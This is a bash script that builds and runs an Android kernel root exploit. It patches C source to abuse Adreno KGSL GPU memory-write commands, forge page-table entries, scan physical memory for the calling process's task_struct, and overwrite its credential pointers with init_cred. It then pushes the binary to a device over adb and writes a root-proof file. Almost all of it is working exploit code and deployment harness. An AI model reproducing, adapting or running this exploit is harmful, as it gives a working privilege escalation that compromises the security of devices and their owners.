#!/usr/bin/env bash
# Endgame without the kernel image base: find OUR task_struct physically in the
# known-readable DRAM band, then point real_cred/cred at init_cred.
#
# Signature: qword at task+0xa00 and task+0xab8 are kernel VAs
# (0xffffffc0....), and task+0x3c8 == getpid().
# Write: mprotect the owner region RW (flush TLB, keep PA), store init_cred VA,
# then mprotect R and zero every forged PTE.
#
# Usage: bash tools/kgsl_rootscan.sh
#        START=0x4a000000 END=0x4c000000 bash tools/kgsl_rootscan.sh   # resume
set -u
cd "$(dirname "$0")/.." || exit 1
NDK_BIN=/home/dev/cdda-bb/tc/android-ndk-r19c/toolchains/llvm/prebuilt/linux-x86_64/bin
CC="$NDK_BIN/armv7a-linux-androideabi27-clang"
SRC_IN=tools/kgsl-a64-kread3.c
SRC_OUT=tools/kgsl-a64-rootscan.c
BIN=/tmp/kgsl-a64-rootscan
CON=/tmp/rootscan.console

[ -f "$SRC_IN" ] || { echo "[-] missing $SRC_IN"; exit 1; }

echo "[*] generating $SRC_OUT"
python3 -I - "$SRC_IN" "$SRC_OUT" <<'PY'
import sys
s=open(sys.argv[1]).read()

helper='''static void gw_window(uint64_t gpage, uint32_t B, uint32_t attr, uint32_t hi,
                      int zero, uint32_t mval){
    mark[0]=0; uint32_t *p=cmd; memset(cmd,0,0x10000);
    for(int e=0;e<512;e++){
        uint32_t lo, hv;
        if(zero){ lo=0; hv=0; }
        else { lo=(uint32_t)((B+(uint32_t)e*0x1000u)&0xFFFFF000u)|attr; hv=hi; }
        *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,gpage+(uint64_t)e*8u); *p++=lo;
        *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,gpage+(uint64_t)e*8u+4u); *p++=hv;
    }
    *p++=t7(CP_EVENT_WRITE,4); *p++=0x1Cu; p=put_addr(p,mgpu); *p++=0u;
    *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,mgpu); *p++=mval;
    submit((unsigned)(p-cmd),mval);
}
'''
i=s.index('int main(void){')
s=s[:i]+helper+s[i:]

a_anchor='    int ec=-1; for(int e=0;e<512;e++){ if(pg[e*2]==0 && pg[e*2+1]==0){ ec=e; break; } }'
b_anchor='    park_forever("kernel read test done");'
a=s.index(a_anchor); b=s.index(b_anchor)
block='''    /* ---- physical task_struct finder + init_cred escalation ---- */
    static const uint64_t INIT_CRED = 0xffffffc0014e6490ULL;
    uint32_t startB=0x48800000u, endB=0x4cc00000u;
    { const char *e=getenv("START"); if(e) startB=(uint32_t)strtoul(e,0,0);
      e=getenv("END"); if(e) endB=(uint32_t)strtoul(e,0,0); }
    uint32_t pid=getpid();
    uint32_t taskPA=0, winB=0; uint64_t credv=0;
    printf("[8] scan %08x-%08x pid=%u\\n",startB,endB,pid);
    for(uint32_t B=startB; B<endB && !taskPA; B+=0x200000u){
        printf("[8w] %08x\\n",B); fflush(0);
        gw_window(gpage,B,alo&0xFFFu,ahi,0,0x4000u+((B>>21)&0x7Fu));
        SETTLE();
        volatile unsigned char *w=(volatile unsigned char*)rb;
        for(uint32_t o=0;o<0x200000u-0x1000u;o+=8u){
            uint64_t v=*(volatile uint64_t*)(w+o);
            if(v<0xffffffc000000000ULL||v>=0xffffffc200000000ULL) continue;
            uint64_t v2=*(volatile uint64_t*)(w+o+0xb8u);
            if(v2<0xffffffc000000000ULL||v2>=0xffffffc200000000ULL) continue;
            if(o<0xa00u) continue;
            uint32_t bo=o-0xa00u;
            if(bo+0xac0u>0x200000u) continue;
            if(*(volatile uint32_t*)(w+bo+0x3c8u)!=pid) continue;
            taskPA=B+bo; winB=B; credv=v;
            printf("[8] TASK pa=%08x cred=%016llx pid=%u\\n",
                   taskPA,(unsigned long long)v,pid);
            break;
        }
        if(!taskPA){ gw_window(gpage,0,0,0,1,0x4800u+((B>>21)&0x7Fu)); SETTLE(); }
    }
    if(!taskPA){ printf("[8] task not found in range\\n"); }
    else {
        mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
        volatile uint64_t *pr=(volatile uint64_t*)((volatile unsigned char*)rb+(taskPA-winB)+0xa00u);
        volatile uint64_t *pc=(volatile uint64_t*)((volatile unsigned char*)rb+(taskPA-winB)+0xab8u);
        printf("[8] before uid=%d cred=%016llx\\n",getuid(),(unsigned long long)*pr);
        *pr=INIT_CRED; *pc=INIT_CRED;
        printf("[8] after uid=%d euid=%d\\n",getuid(),geteuid());
        if(getuid()==0){
            int f=open("/data/local/tmp/root_proof",O_WRONLY|O_CREAT|O_TRUNC,0644);
            if(f>=0){ ssize_t z=write(f,"ROOT\\n",5); (void)z; close(f); }
            printf("[8] ROOT achieved\\n");
        }
        mprotect((void*)rb, RSTRIDE, PROT_READ);
        gw_window(gpage,0,0,0,1,0x5000u);
        SETTLE();
        printf("[8] disarmed\\n");
    }
'''
s=s[:a]+block+s[b:]
open(sys.argv[2],'w').write(s)
print("rootscan generated")
PY
[ $? -eq 0 ] || { echo "[-] generation failed"; exit 1; }

echo "[*] building $BIN"
"$CC" -static -O2 -w -o "$BIN" "$SRC_OUT" || { echo "[-] build failed"; exit 1; }
ls -l "$BIN" || exit 1

echo "[*] wait for device"
adb wait-for-device || { echo "[-] no device"; exit 1; }
adb reboot || true
adb wait-for-device || { echo "[-] device did not return"; exit 1; }
adb shell 'i=0; while [ "$(getprop sys.boot_completed)" != 1 ] && [ $i -lt 60 ]; do sleep 2; i=$((i+1)); done; echo booted' || true

echo "[*] push + run (foreground, 120 s cap)"
adb push "$BIN" /data/local/tmp/ >/dev/null || { echo "[-] push failed"; exit 1; }
: > "$CON"
EXTRA=""
[ -n "${START:-}" ] && EXTRA="$EXTRA START=$START"
[ -n "${END:-}" ] && EXTRA="$EXTRA END=$END"
timeout 120 adb shell "chmod 755 /data/local/tmp/kgsl-a64-rootscan; env ALIAS=1$EXTRA /data/local/tmp/kgsl-a64-rootscan" 2>&1 | tee "$CON"

echo
echo "[*] results:"
grep -E "^\[8\]|^\[8w\]|KREAD|ROOT" "$CON" | tail -25
echo
echo "[i] if a window panics, resume after it: START=<next 2MB> bash tools/kgsl_rootscan.sh"
